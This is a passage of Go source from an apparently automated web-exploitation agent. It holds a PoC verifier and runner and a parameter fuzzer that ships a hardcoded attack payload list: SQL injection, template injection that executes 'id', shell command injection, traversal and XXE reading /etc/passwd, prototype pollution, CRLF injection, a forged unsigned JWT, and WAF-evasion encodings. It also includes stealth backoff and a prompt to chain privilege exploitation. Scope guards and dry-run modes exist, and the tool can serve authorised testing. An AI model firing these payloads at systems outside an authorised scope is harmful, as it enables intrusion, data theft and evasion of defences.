PAYLOAD = _CFG.get("payload", "")
PARAM_NAME = (_CFG.get("param_name") or "q").strip() or "q"
PARAM_LOC = (_CFG.get("param_location") or "").strip().lower()
TIMING_MS = int(_CFG.get("timing_threshold_ms") or 0)
FOLLOW_REDIR = bool(_CFG.get("follow_redirects"))
STEPS = _CFG.get("steps") or []
CRITERIA = _CFG["criteria"]
HEADERS = _CFG.get("headers") or {}
VULN_CLASS = _CFG["vuln_class"]

def _merge_query(url, param, val):
    if not val:
        return url
    parsed = urllib.parse.urlsplit(url)
    pairs = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
    updated = False
    for i, (k, _) in enumerate(pairs):
        if k == param:
            pairs[i] = (k, val)
            updated = True
    if not updated:
        pairs.append((param, val))
    return urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, parsed.path, urllib.parse.urlencode(pairs), parsed.fragment))

def _send(url, method, body_bytes, hdrs):
    if _GUARD is None:
        raise RuntimeError("artex_guard unavailable: refusing unguarded PoC request")
    _GUARD.enforce_program_profile(url, method=method)
    ctx = ssl.create_default_context()
    if os.environ.get("ARTEX_VERIFY_TLS", "0") != "1":
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    req = urllib.request.Request(url, data=body_bytes, headers=hdrs, method=method)
    class _NoRedir(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, req, fp, code, msg, headers, newurl):
            return None
    handlers = [urllib.request.HTTPSHandler(context=ctx)]
    if FOLLOW_REDIR:
        handlers.append(_GUARD.ScopedRedirectHandler())
    else:
        handlers.append(_NoRedir())
    opener = urllib.request.build_opener(*handlers)
    resp = opener.open(req, timeout=15)
    raw = resp.read(262144)
    return int(getattr(resp, "status", 200)), dict(resp.headers), raw.decode("utf-8", "replace")

def verify():
    print(f"[*] Starting autonomous verification for {TARGET}")
    print(f"[*] Vulnerability Class: {VULN_CLASS}")
    vars_ctx = {}
    try:
        if STEPS:
            for idx, st in enumerate(STEPS):
                sm = (st.get("method") or "GET").upper()
                su = str(st.get("url") or TARGET)
                sb = st.get("body")
                sh = dict(HEADERS)
                sh.update(st.get("headers") or {})
                for k, v in vars_ctx.items():
                    su = su.replace("{{" + k + "}}", v)
                    if isinstance(sb, str):
                        sb = sb.replace("{{" + k + "}}", v)
                for k, hv in list(sh.items()):
                    for vk, vv in vars_ctx.items():
                        sh[k] = str(hv).replace("{{" + vk + "}}", vv)
                b_bytes = sb.encode("utf-8") if isinstance(sb, str) and sm not in ("GET", "HEAD") else None
                try:
                    sc, rh, rtxt = _send(su, sm, b_bytes, sh)
                except urllib.error.HTTPError as he:
                    sc, rh, rtxt = int(he.code), dict(he.headers or {}), he.read(65536).decode("utf-8", "replace")
                print(f"[*] Step {idx+1} {sm} {su} -> {sc}")
                rx = st.get("extract_regex")
                ev = st.get("extract_var")
                if rx and ev:
                    m = re.search(rx, rtxt)
                    if m:
                        vars_ctx[ev] = m.group(1) if m.groups() else m.group(0)
        start_time = time.time()
        send_url = TARGET
        send_body = None
        if METHOD in ("GET", "HEAD") or PARAM_LOC == "query":
            send_url = _merge_query(TARGET, PARAM_NAME, PAYLOAD)
        elif PAYLOAD:
            send_body = PAYLOAD.encode("utf-8")
        try:
            status, r_hdrs, text = _send(send_url, METHOD, send_body, HEADERS)
        except urllib.error.HTTPError as he:
            status = int(he.code)
            r_hdrs = dict(he.headers or {})
            text = he.read(262144).decode("utf-8", "replace")
        elapsed = time.time() - start_time
        print(f"[*] Response Status: {status}, Length: {len(text)}, Time: {elapsed:.2f}s")
        timing_ok = (TIMING_MS > 0 and elapsed * 1000.0 >= TIMING_MS)
        if (CRITERIA and CRITERIA in text) or timing_ok:
            print(f"[+] [CONFIRMED] Verification criteria matched in response!")
            return True
        print(f"[-] Criteria '{CRITERIA}' not found in response text.")
        return False
    except Exception as e:
        print(f"[!] Execution failed: {e}")
        return False

if __name__ == "__main__":
    success = verify()
    sys.exit(0 if success else 1)
`, safeCommentTarget, cfgB64)

			if err := os.MkdirAll(filepath.Dir(targetPath), 0o755); err != nil {
				return toolErrorf("创建 PoC 目录失败: %v", err), nil
			}
			if err := os.WriteFile(targetPath, []byte(code), 0o700); err != nil {
				return toolErrorf("保存 PoC 脚本失败: %v", err), nil
			}

			shouldVerify := true
			if args.AutoVerify != nil {
				shouldVerify = *args.AutoVerify
			}

			if !shouldVerify {
				return jsonResult(map[string]any{
					"file_path":   targetPath,
					"vuln_class":  args.VulnClass,
					"run_command": fmt.Sprintf("python %s", targetPath),
					"status":      "脚本已生成（未执行自动验证）",
				})
			}

			pyBin := sandbox.RunnerPythonBin()
			if !sandbox.ActiveRunner().IsRemote() {
				pyBin = ""
				for _, cand := range []string{"python3", "python", "py"} {
					if p, err := exec.LookPath(cand); err == nil {
						pyBin = p
						break
					}
				}
			}

			if pyBin == "" {
				return jsonResult(map[string]any{
					"file_path":   targetPath,
					"status":      "PoC 脚本已写入，但系统 PATH 未检测到 python，请使用 Bash 手工验证",
					"run_command": fmt.Sprintf("python %s", targetPath),
				})
			}

			ctxTimeout, cancel := context.WithTimeout(ctx, 20*time.Second)
			defer cancel()

			execHost := extractHostFromRawURL(args.TargetURL)
			execStart := time.Now()
			execRes, runErr := sandbox.ActiveRunner().Exec(ctxTimeout, sandbox.ExecRequest{
				Program:    pyBin,
				Args:       []string{targetPath},
				WorkingDir: filepath.Dir(targetPath),
				Env:        sandbox.ScrubEnvironment(append(workerBashEnv(t.taskID, t.egressProxy, t.egressCA), t.pythonExecEnvForHost(execHost)...)),
				Timeout:    t.scaledExecTimeout(ctx, 20*time.Second),
			})
			durMs := time.Since(execStart).Milliseconds()

			exitCode := 0
			stdoutStr := ""
			stderrStr := ""
			if runErr != nil {
				exitCode = -1
				stderrStr = runErr.Error()
			} else if execRes != nil {
				exitCode = execRes.ExitCode
				stdoutStr = execRes.Output
				if execRes.Error != "" {
					stderrStr = execRes.Error
				}
			}

			crit := strings.TrimSpace(args.SuccessCriteria)
			hasProof := strings.TrimSpace(stdoutStr) != "" &&
				(strings.Contains(stdoutStr, "[CONFIRMED]") || (crit != "" && strings.Contains(stdoutStr, crit)))
			isConfirmed := runErr == nil && exitCode == 0 && hasProof
			verdict := "CONFIRMED_VULNERABLE"
			action := "漏洞确定性成立！已获取确凿执行回显，请立即调用 report_finding 登记漏洞并串联下一步权限利用"
			validationMarker := ""
			if isConfirmed {
				tok := fmt.Sprintf("%08x", time.Now().UnixNano()&0xffffffff)
				if len(tok) > 16 {
					tok = tok[:16]
				}
				validationMarker = MintValidationMarkerWithNonce(t.taskID, "pocverify", tok)
			} else {
				verdict = "UNVERIFIED_OR_FAILED"
				action = "验证断言未命中或执行异常，请根据输出调整 Payload 或 SuccessCriteria 重新迭代"
			}

			outPayload := map[string]any{
				"file_path":                targetPath,
				"verification_verdict":     verdict,
				"is_confirmed_vulnerable":  isConfirmed,
				"exit_code":                exitCode,
				"execution_duration_ms":    durMs,
				"stdout":                   stdoutStr,
				"stderr":                   stderrStr,
				"ready_for_report_finding": isConfirmed,
				"recommended_action":       action,
			}
			if validationMarker != "" {
				outPayload["validation_marker"] = validationMarker
			}
			return jsonResult(outPayload)
		},
	)
}

// ============================================================================
// 7. Adaptive Structural & JSON Mutation Engine (fuzz_param)
// ============================================================================

func setJSONPath(root any, path string, newVal any) any {
	parts := strings.Split(path, ".")
	return setJSONPathRecursive(root, parts, newVal)
}

func setJSONPathRecursive(curr any, parts []string, newVal any) any {
	if len(parts) == 0 {
		return newVal
	}
	head := parts[0]
	tail := parts[1:]

	switch obj := curr.(type) {
	case map[string]any:
		if len(tail) == 0 {
			obj[head] = newVal
			return obj
		}
		child, exists := obj[head]
		if !exists {
			child = make(map[string]any)
		}
		obj[head] = setJSONPathRecursive(child, tail, newVal)
		return obj
	case []any:
		idx, err := strconv.Atoi(head)
		if err == nil && idx >= 0 && idx < len(obj) {
			if len(tail) == 0 {
				obj[idx] = newVal
				return obj
			}
			obj[idx] = setJSONPathRecursive(obj[idx], tail, newVal)
			return obj
		}
		return curr
	default:
		if len(tail) == 0 {
			m := make(map[string]any)
			m[head] = newVal
			return m
		}
		return curr
	}
}

func generateMutations(category string, custom []string) []any {
	muts := []any{}
	cat := strings.ToLower(strings.TrimSpace(category))
	includeAll := cat == "" || cat == "all"

	// 1. Type Confusion / Juggling / NoSQL
	if includeAll || cat == "type_confusion" || cat == "nosql" {
		muts = append(muts,
			map[string]any{"$gt": ""},
			map[string]any{"$ne": nil},
			map[string]any{"$regex": ".*"},
			[]any{"admin"},
			[]any{1, 2},
			0, -1, 2147483647,
			true, false, nil,
			map[string]any{}, []any{},
		)
	}

	// 2. Boundary & Overflow (scaling to 16KB / 64KB limits)
	if includeAll || cat == "boundary" || cat == "overflow" {
		muts = append(muts,
			"9223372036854775807",
			"-9223372036854775808",
			"4294967296",
			"1e308", "NaN", "Infinity", "-Infinity",
			strings.Repeat("A", 2048),
			strings.Repeat("A", 16384),
			strings.Repeat("%n", 32),
		)
	}

	// 3. Syntax Breakers, SQLi, CMDi & SSTI Escapes
	if includeAll || cat == "syntax" || cat == "injection" || cat == "ssti_escape" {
		muts = append(muts,
			"'\"`", "';--", "\")--", "' OR '1'='1", "' UNION SELECT NULL,NULL-- ",
			"1;SELECT PG_SLEEP(5)--", "1;WAITFOR DELAY '0:0:5'--",
			"${7*7}", "{{7*7}}", "<%= 7*7 %>", "{{7*'7'}}",
			"{{1337*7331}}", "${1337*7331}", "#{1337*7331}", "{1337*7331}",
			"{{''.__class__.__mro__[1].__subclasses__()}}",
			"${T(java.lang.Runtime).getRuntime().exec('id')}",
			";id;#", "|id", "`id`", "$(id)", "&&id", "';id;'",
		)
	}

	// 4. Traversal & WAF Evasion Encodings
	if includeAll || cat == "traversal" || cat == "waf_bypass" {
		muts = append(muts,
			"../../../../../../etc/passwd",
			"..\\..\\..\\..\\windows\\win.ini",
			"..%2f..%2f..%2f..%2fetc%2fpasswd",
			"..%252f..%252f..%252f..%252fetc%252fpasswd",
			"..%c0%af..%c0%afetc/passwd",
			"....//....//....//etc/passwd",
			"php://filter/convert.base64-encode/resource=/etc/passwd",
			"%00",
			"..;/", "%2e%2e;/", "\\u002e\\u002e/",
			"/*!50000OR*/ 1=1--+",
		)
	}

	// 5. XXE, Deserialization, Prototype Pollution & Mass Assignment
	if includeAll || cat == "parser_diff" || cat == "mass_assignment" || cat == "xxe" || cat == "deserialization" || cat == "prototype_pollution" {
		muts = append(muts,
			map[string]any{"role": "admin", "is_admin": true, "verified": true, "permissions": []string{"*"}},
			map[string]any{"__proto__": map[string]any{"polluted": true, "isAdmin": true}},
			map[string]any{"constructor": map[string]any{"prototype": map[string]any{"isAdmin": true}}},
			`<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>`,
			`O:8:"stdClass":1:{s:1:"a";s:1:"b";}`,
			`{"@type":"java.net.Inet4Address","val":"artex.invalid"}`,
			"<svg/onload=alert(1)>artex_xss_canary",
		)
	}

	// 6. Real Header Overrides, CRLF & HPP Smuggling
	if includeAll || cat == "header_override" {
		muts = append(muts,
			map[string]any{"_header": "X-Original-URL", "_value": "/admin"},
			map[string]any{"_header": "X-Rewrite-URL", "_value": "/admin"},
			map[string]any{"_header": "X-Forwarded-For", "_value": "127.0.0.1"},
			map[string]any{"_header": "X-Real-IP", "_value": "127.0.0.1"},
			map[string]any{"_header": "X-HTTP-Method-Override", "_value": "PUT"},
		)
	}
	if includeAll || cat == "crlf" || cat == "smuggling" {
		muts = append(muts,
			"test%0d%0aX-Artex-CRLF:1",
			"test\r\nX-Artex-CRLF:1",
			"1%E5%98%8A%E5%98%8DX-Artex-CRLF:1",
		)
	}
	if includeAll || cat == "hpp_smuggle" {
		muts = append(muts,
			map[string]any{"_hpp": []string{"1", "admin"}},
			map[string]any{"_hpp": []string{"guest", "1' OR '1'='1"}},
		)
	}
	if includeAll || cat == "jwt_attack" {
		muts = append(muts,
			map[string]any{"_header": "Authorization", "_value": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9."},
		)
	}
	if includeAll || cat == "waf_bypass" || cat == "injection" || cat == "syntax" {
		for _, cand := range payload.SynthesizeAdaptivePayloads(payload.AdaptiveSpec{VulnClass: "sqli", WAFVendor: "generic"}) {
			muts = append(muts, cand.Payload)
		}
		for _, cand := range payload.SynthesizeAdaptivePayloads(payload.AdaptiveSpec{VulnClass: "xss", WAFVendor: "generic"}) {
			muts = append(muts, cand.Payload)
		}
	}

	for _, c := range custom {
		muts = append(muts, c)
	}
	return muts
}

func (t *ToolSet) fuzzParam() actool.CoreTool {
	return writeTool(
		"fuzz_param",
		"【自适应深度参数变异模糊测试器（Cairn 持续 0-day 探测引擎）】对指定接口与参数执行自适应靶向变异，挖掘解析器崩溃、类型混淆与隐蔽注入点。\n"+
			"核心优势：\n"+
			"1. 全协议位置支持：支持 query、form 以及深度 json 报文（通过点分路径定位并变异嵌套 JSON 节点，如 user.role 或 items.0.id）。\n"+
			"2. 多维靶向变异：覆盖类型混淆（NoSQL $gt / 数组注入 / 布尔混淆）、边界极值（MAX_INT64 / NaN / 缓冲区）、语法跳出与跨平台双编码穿越。\n"+
			"3. 自动对照差分分析：自动提取基线状态与延时，精准检测状态码异变、显著长度震荡、报错堆栈泄露与时间盲注延时。\n"+
			"返回：异常触发载荷清单、状态码漂移、长度 Delta 与可利用性评估。",
		obj(map[string]any{
			"url":                str("目标端点完整 URL"),
			"param_name":         str("要变异测试的参数名（JSON 模式支持点分路径如 user.id 或 items.0.price）"),
			"param_in":           str("参数位置：query|form|json|xml|multipart|header|cookie|path（默认 query）"),
			"raw_body":           str("JSON、XML 或 Form 报文模板（配合 json/xml/form 模式使用）"),
			"base_value":         str("参数基线正常值（如 1、test）"),
			"category":           str("变异模式：all|type_confusion|nosql|boundary|syntax|injection|ssti_escape|traversal|waf_bypass|parser_diff|mass_assignment|xxe|deserialization|prototype_pollution|header_override|hpp_smuggle|crlf|smuggling|jwt_attack（默认 all）"),
			"custom_payloads":    map[string]any{"type": "array", "items": map[string]any{"type": "string"}, "description": "自定义附加变异载荷清单"},
			"method":             str("HTTP 方法：GET|POST|PUT|PATCH（默认 GET）"),
			"session":            str("复用会话名称（默认 default）"),
			"route_through_burp": boolp("是否经 Burp Proxy (:8080) 发送以便进入 Proxy History/Scanner（配置了 BURP_PROXY_URL/BURP_HOST 时默认 true）"),
		}, "url", "param_name"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var args struct {
				URL              string   `json:"url"`
				ParamName        string   `json:"param_name"`
				ParamIn          string   `json:"param_in"`
				RawBody          string   `json:"raw_body"`
				BaseValue        string   `json:"base_value"`
				Category         string   `json:"category"`
				CustomPayloads   []string `json:"custom_payloads"`
				Method           string   `json:"method"`
				Session          string   `json:"session"`
				RouteThroughBurp *bool    `json:"route_through_burp"`
			}
			if err := json.Unmarshal(in, &args); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}

			paramIn := strings.ToLower(args.ParamIn)
			if paramIn == "" {
				paramIn = "query"
			}
			method := strings.ToUpper(args.Method)
			if method == "" {
				if paramIn == "json" || paramIn == "form" || paramIn == "xml" || paramIn == "multipart" {
					method = "POST"
				} else {
					method = "GET"
				}
			}
			targetURL := strings.TrimSpace(args.URL)
			if allowed, reason := t.authorizeWebTarget(ctx, targetURL); !allowed {
				return toolError("【范围安全拦截】" + reason), nil
			}
			mode := t.EffectiveExploitationMode()
			if (t.dryRun || mode == db.ExploitationModeDryRun) && !isSafeHTTPMethod(method) {
				return jsonResult(map[string]any{
					"target_url":        targetURL,
					"parameter":         args.ParamName,
					"param_location":    paramIn,
					"exploitation_mode": mode,
					"status":            "skipped_dry_run",
					"reason":            "dry_run mode blocks mutating fuzz_param method " + method,
				})
			}
			if mode == db.ExploitationModeNonDestructive && !isSafeHTTPMethod(method) && reDestructivePath.MatchString(targetURL) {
				return jsonResult(map[string]any{
					"target_url":        targetURL,
					"parameter":         args.ParamName,
					"param_location":    paramIn,
					"exploitation_mode": mode,
					"status":            "skipped_non_destructive",
					"reason":            "non_destructive mode blocks mutating request to destructive route",
				})
			}
			releaseSlot, pErr := t.preflightProgramHTTP(ctx, method, targetURL)
			if pErr != nil {
				return toolError("【范围安全拦截】" + pErr.Error()), nil
			}
			// Release initial validation slot immediately so the per-request loop
			// acquires and releases one paced slot per probe without self-deadlocking at MaxConcurrent=1.
			releaseSlot()

			proxyURL := resolveSessionProxyURL(args.RouteThroughBurp)
			if proxyURL != "" || envProxyActive(nil) {
				if err := verifyProxiedTargetIPs(ctx, t.taskID, targetURL); err != nil {
					return toolError("【代理目标 SSRF 拦截】" + err.Error()), nil
				}
			}
			state := getTaskSessionClientWithProxy(t.taskID, args.Session, 12*time.Second, proxyURL)

			category := args.Category
			if category == "" {
				category = "all"
			}

			mutations := generateMutations(category, args.CustomPayloads)
			tb := GetTaskBlackboard(t.taskID)
			hostIntel := tb.QueryHostIntelligence(extractHostFromRawURL(targetURL), targetURL)
			seenAdaptive := map[string]bool{}
			for _, m := range mutations {
				seenAdaptive[fmt.Sprintf("%v", m)] = true
			}
			// Prioritize swarm-learned winning bypasses for this host/WAF right at the front.
			if hostIntel.KnownWAF != "" || len(hostIntel.WinningBypasses) > 0 {
				var front []any
				for _, wb := range hostIntel.WinningBypasses {
					if wb.Encoding != "" {
						for _, baseCand := range payload.SynthesizeAdaptivePayloads(payload.AdaptiveSpec{
							VulnClass: "sqli",
							WAFVendor: hostIntel.KnownWAF,
							BaseValue: args.BaseValue,
						}) {
							encP := payload.TransformWebPayload(baseCand.Payload, wb.Encoding)
							if !seenAdaptive[encP] {
								seenAdaptive[encP] = true
								front = append(front, encP)
							}
						}
					}
					if wb.HeaderTrick != "" && strings.Contains(wb.HeaderTrick, ":") {
						hk, hv, _ := strings.Cut(wb.HeaderTrick, ":")
						front = append(front, map[string]any{"_header": strings.TrimSpace(hk), "_value": strings.TrimSpace(hv)})
					}
				}
				if len(front) > 0 {
					mutations = append(front, mutations...)
				}
			}
			if mode == db.ExploitationModeMaximumDestructive {
				extraMax := []any{
					map[string]any{"_header": "X-HTTP-Method-Override", "_value": "PUT"},
					map[string]any{"_header": "X-HTTP-Method-Override", "_value": "PATCH"},
					map[string]any{"_header": "X-Original-URL", "_value": "/admin"},
					map[string]any{"_header": "X-Rewrite-URL", "_value": "/admin"},
					`{"role":"admin","is_admin":true}`,
				}
				mutations = append(mutations, extraMax...)
			}

			// 1. 基线请求 (使用 BaseValue 建立真实正常行为基线 + 快速栈指纹采样)
			baselineStart := time.Now()
			baseURL := targetURL
			var baseReq *http.Request
			if strings.TrimSpace(args.BaseValue) != "" {
				if paramIn == "json" {
					var doc any = map[string]any{}
					if strings.TrimSpace(args.RawBody) != "" {
						_ = json.Unmarshal([]byte(args.RawBody), &doc)
					}
					doc = setJSONPath(doc, args.ParamName, args.BaseValue)
					jb, _ := json.Marshal(doc)
					baseReq, _ = http.NewRequestWithContext(ctx, method, baseURL, bytes.NewReader(jb))
					if baseReq != nil {
						baseReq.Header.Set("Content-Type", "application/json")
					}
				} else if paramIn == "form" {
					fv := url.Values{}
					fv.Set(args.ParamName, args.BaseValue)
					baseReq, _ = http.NewRequestWithContext(ctx, method, baseURL, strings.NewReader(fv.Encode()))
					if baseReq != nil {
						baseReq.Header.Set("Content-Type", "application/x-www-form-urlencoded")
					}
				} else if u, uerr := url.Parse(baseURL); uerr == nil && u != nil {
					q := u.Query()
					q.Set(args.ParamName, args.BaseValue)
					u.RawQuery = q.Encode()
					baseURL = u.String()
				}
			}
			if baseReq == nil {
				baseReq, _ = http.NewRequestWithContext(ctx, method, baseURL, nil)
				if paramIn == "json" && args.RawBody != "" {
					baseReq, _ = http.NewRequestWithContext(ctx, method, baseURL, strings.NewReader(args.RawBody))
					if baseReq != nil {
						baseReq.Header.Set("Content-Type", "application/json")
					}
				}
			}
			if err := WaitTargetGuard(ctx, t.taskID, baseURL); err != nil {
				return toolErrorf("基线请求反封锁等待被取消: %v", err), nil
			}
			prepareSessionHTTPRequest(baseReq, state, nil, false)
			baseResp, err := state.client.Do(baseReq)
			baseStatus := 0
			baseLen := 0
			baseBodyStr := ""
			baseHasCRLFHeader := false
			stackHint := ""
			baseDuration := time.Since(baselineStart).Milliseconds()
			if err == nil {
				baseStatus = baseResp.StatusCode
				baseHasCRLFHeader = baseResp.Header.Get("X-Artex-CRLF") == "1"
				stackHint = strings.ToLower(strings.TrimSpace(baseResp.Header.Get("Server") + " " + baseResp.Header.Get("X-Powered-By")))
				b, _, _ := readBoundedHTTPBody(baseResp, 128*1024, 1500*time.Millisecond)
				baseLen = len(b)
				baseBodyStr = strings.ToLower(string(b))
				baseResp.Body.Close()
			}

			type Anomaly struct {
				PayloadDescription string `json:"payload_description"`
				StatusCode         int    `json:"status_code"`
				ResponseLength     int    `json:"response_length"`
				DeltaBytes         int    `json:"delta_bytes"`
				DurationMs         int64  `json:"duration_ms"`
				Severity           string `json:"severity"`
				Clue               string `json:"clue"`
			}

			anomalies := []Anomaly{}
			capProf := EffectiveCapabilityProfile(t.taskID)
			unlimitedWAFWaves := capProf.IsKnobUnlimited(capProf.FuzzParamWaves)
			maxWAFWaves := capProf.FuzzParamWaves
			if !unlimitedWAFWaves && maxWAFWaves <= 0 {
				maxWAFWaves = 1
			}
			unlimitedWaveSize := capProf.IsKnobUnlimited(capProf.FuzzParamWaveSize)
			waveBudget := capProf.FuzzParamWaveSize
			if !unlimitedWaveSize && waveBudget <= 0 {
				waveBudget = 96
			}
			unlimitedRateRetries := capProf.IsKnobUnlimited(capProf.FuzzParamRateRetries)
			maxRateRetries := capProf.FuzzParamRateRetries
			if !unlimitedRateRetries && maxRateRetries <= 0 {
				maxRateRetries = 1
			}
			stallCutoff := capProf.Protection.UnlimitedStallCutoff
			if stallCutoff <= 0 {
				stallCutoff = 4
			}
			wafWavesUsed := 0
			lastBypassTrigger := ""
			rateRetriesByKey := map[string]int{}

			for idx := 0; idx < len(mutations); idx++ {
				if ctx.Err() != nil || IsHostAuthLocked(t.taskID, targetURL) {
					break
				}
				p := mutations[idx]
				var req *http.Request
				payloadDesc := fmt.Sprintf("%v", p)

				if mMap, ok := p.(map[string]any); ok {
					if hName, hasH := mMap["_header"].(string); hasH && hName != "" {
						hVal := fmt.Sprintf("%v", mMap["_value"])
						req, _ = http.NewRequestWithContext(ctx, method, targetURL, nil)
						if req != nil {
							req.Header.Set(hName, hVal)
						}
					} else if hppVals, hasHPP := mMap["_hpp"].([]string); hasHPP && len(hppVals) > 0 {
						if u, perr := url.Parse(targetURL); perr == nil && u != nil {
							q := u.Query()
							q.Del(args.ParamName)
							for _, hv := range hppVals {
								q.Add(args.ParamName, hv)
							}
							u.RawQuery = q.Encode()
							req, _ = http.NewRequestWithContext(ctx, method, u.String(), nil)
						}
					}
				}

				if req == nil {
					switch paramIn {
					case "query":
						if u, perr := url.Parse(targetURL); perr == nil && u != nil {
							valStr := fmt.Sprintf("%v", p)
							if strings.Contains(valStr, "%") {
								q := u.Query()
								q.Del(args.ParamName)
								rest := q.Encode()
								pair := url.QueryEscape(args.ParamName) + "=" + strings.ReplaceAll(strings.ReplaceAll(valStr, " ", "%20"), "&", "%26")
								if rest != "" {
									u.RawQuery = rest + "&" + pair
								} else {
									u.RawQuery = pair
								}
							} else {
								q := u.Query()
								q.Set(args.ParamName, valStr)
								u.RawQuery = q.Encode()
							}
							req, _ = http.NewRequestWithContext(ctx, method, u.String(), nil)
						}
					case "path":
						if u, perr := url.Parse(targetURL); perr == nil && u != nil {
							seg := strings.ReplaceAll(fmt.Sprintf("%v", p), " ", "%20")
							u.Path = strings.TrimRight(u.Path, "/") + "/" + strings.TrimLeft(seg, "/")
							req, _ = http.NewRequestWithContext(ctx, method, u.String(), nil)
						}
					case "json":
						var jsonObj any
						if args.RawBody != "" {
							_ = json.Unmarshal([]byte(args.RawBody), &jsonObj)
						}
						if jsonObj == nil {
							jsonObj = make(map[string]any)
						}
						modified := setJSONPath(jsonObj, args.ParamName, p)
						mBytes, _ := json.Marshal(modified)
						req, _ = http.NewRequestWithContext(ctx, method, targetURL, bytes.NewReader(mBytes))
						if req != nil {
							req.Header.Set("Content-Type", "application/json")
						}
					case "xml":
						xmlVal := fmt.Sprintf("%v", p)
						bodyStr := xmlVal
						if !strings.HasPrefix(strings.TrimSpace(xmlVal), "<?xml") && !strings.Contains(xmlVal, "<!DOCTYPE") {
							tag := args.ParamName
							if tag == "" {
								tag = "param"
							}
							bodyStr = fmt.Sprintf("<root><%s>%s</%s></root>", tag, xmlVal, tag)
						}
						req, _ = http.NewRequestWithContext(ctx, method, targetURL, strings.NewReader(bodyStr))
						if req != nil {
							req.Header.Set("Content-Type", "application/xml")
						}
					case "multipart":
						var buf bytes.Buffer
						mw := multipart.NewWriter(&buf)
						_ = mw.WriteField(args.ParamName, fmt.Sprintf("%v", p))
						_ = mw.Close()
						req, _ = http.NewRequestWithContext(ctx, method, targetURL, &buf)
						if req != nil {
							req.Header.Set("Content-Type", mw.FormDataContentType())
						}
					case "header":
						req, _ = http.NewRequestWithContext(ctx, method, targetURL, nil)
						if req != nil {
							req.Header.Set(args.ParamName, fmt.Sprintf("%v", p))
						}
					case "cookie":
						req, _ = http.NewRequestWithContext(ctx, method, targetURL, nil)
						if req != nil {
							req.AddCookie(&http.Cookie{Name: args.ParamName, Value: fmt.Sprintf("%v", p)})
						}
					default: // form respects configured method (POST/PUT/PATCH/DELETE)
						data := url.Values{}
						if args.RawBody != "" {
							if baseV, perr := url.ParseQuery(args.RawBody); perr == nil {
								data = baseV
							}
						}
						data.Set(args.ParamName, fmt.Sprintf("%v", p))
						req, _ = http.NewRequestWithContext(ctx, method, targetURL, strings.NewReader(data.Encode()))
						if req != nil {
							req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
						}
					}
				}

				if req == nil {
					continue
				}
				iterRel, iterErr := t.preflightProgramHTTP(ctx, req.Method, req.URL.String())
				if iterErr != nil {
					continue
				}
				prepareSessionHTTPRequest(req, state, nil, false)

				t0 := time.Now()
				resp, err := state.client.Do(req)
				iterRel()
				dur := time.Since(t0).Milliseconds()
				if err != nil {
					continue
				}
				body, _, _ := readBoundedHTTPBody(resp, 256*1024, 1500*time.Millisecond)
				respHeaders := resp.Header
				resp.Body.Close()

				delta := len(body) - baseLen
				clue := ""
				severity := "INFO"
				rawBody := string(body)
				bodyStr := strings.ToLower(rawBody)

				hdrFlat := make(map[string]string, len(respHeaders))
				for hk, hv := range respHeaders {
					if len(hv) > 0 {
						hdrFlat[hk] = hv[0]
					}
				}
				preFC := ClassifyFailureCatchAll(resp.StatusCode, hdrFlat, rawBody, resp.StatusCode >= 400)
				if preFC.Class == FailHumanChallenge && t.taskID > 0 {
					if clr := t.maybeTriggerHumanClearance(ctx, targetURL, resp.StatusCode, preFC, true); clr != nil && clr.Resolved {
						mutations = append(mutations, p)
						continue
					}
				}

				if resp.StatusCode == 429 {
					fHost := extractHostFromRawURL(targetURL)
					authLocked := RecordTargetGuardSignal(t.taskID, targetURL, 429, FailRateLimited, 0, rawBody)
					tb.RecordAttemptOutcome(AttemptOutcome{
						Host:            fHost,
						EndpointPattern: targetURL,
						ToolName:        "fuzz_param",
						Class:           FailRateLimited,
						Success:         false,
						ErrorSample:     fmt.Sprintf("HTTP 429 on %s", args.ParamName),
					})
					waitMs := 350 * (1 << min(rateRetriesByKey[payloadDesc], 4))
					if capProf.StealthBackoffMinMs > waitMs {
						waitMs = capProf.StealthBackoffMinMs
					}
					maxBackoff := capProf.ValidatorBackoffMaxMs
					if capProf.StealthBackoffMaxMs > maxBackoff {
						maxBackoff = capProf.StealthBackoffMaxMs
					}
					if maxBackoff >= 1000 && waitMs > maxBackoff {
						waitMs = maxBackoff
					}
					select {
					case <-ctx.Done():
					case <-time.After(time.Duration(waitMs) * time.Millisecond):
					}
					_ = WaitTargetGuard(ctx, t.taskID, targetURL)
					maxRatePerKey := maxRateRetries
					if unlimitedRateRetries {
						maxRatePerKey = max(stallCutoff*4, 12)
					}
					if authLocked {
						break
					}
					if rateRetriesByKey[payloadDesc] < maxRatePerKey {
						rateRetriesByKey[payloadDesc]++
						mutations = append(mutations, p)
						continue
					}
				} else if (resp.StatusCode == 403 || resp.StatusCode == 406) && (unlimitedWAFWaves || wafWavesUsed < maxWAFWaves) && baseStatus != 403 && baseStatus != 406 {
					wafWavesUsed++
					waveAdded := 0
					hdrMap := map[string]string{}
					for hk, hv := range respHeaders {
						if len(hv) > 0 {
							hdrMap[hk] = hv[0]
						}
					}
					fc := ClassifyFailure(resp.StatusCode, hdrMap, rawBody)
					guardClass := fc.Class
					if guardClass == FailWAFBlock && fc.WAFVendor == "" && IsAuthLockoutSignal(resp.StatusCode, rawBody) {
						guardClass = FailAuthStale
					}
					authLocked := RecordTargetGuardSignal(t.taskID, targetURL, resp.StatusCode, guardClass, fc.RetryAfterSec, rawBody)
					lastBypassTrigger = fc.WAFVendor
					fHost := extractHostFromRawURL(targetURL)
					tb.RecordAttemptOutcome(AttemptOutcome{
						Host:            fHost,
						WAFVendor:       fc.WAFVendor,
						EndpointPattern: targetURL,
						ToolName:        "fuzz_param",
						Class:           guardClass,
						Success:         false,
						Technique:       payloadDesc,
						ContentType:     req.Header.Get("Content-Type"),
						IdentityProfile: opsec.ActiveProfileForTarget(t.taskID, fHost).ID,
						ErrorSample:     fmt.Sprintf("HTTP %d (%s)", resp.StatusCode, fc.WAFVendor),
					})
					if authLocked {
						unlimitedWAFWaves = false
						maxWAFWaves = wafWavesUsed
						break
					}
					if wafWavesUsed >= 2 && !authLocked {
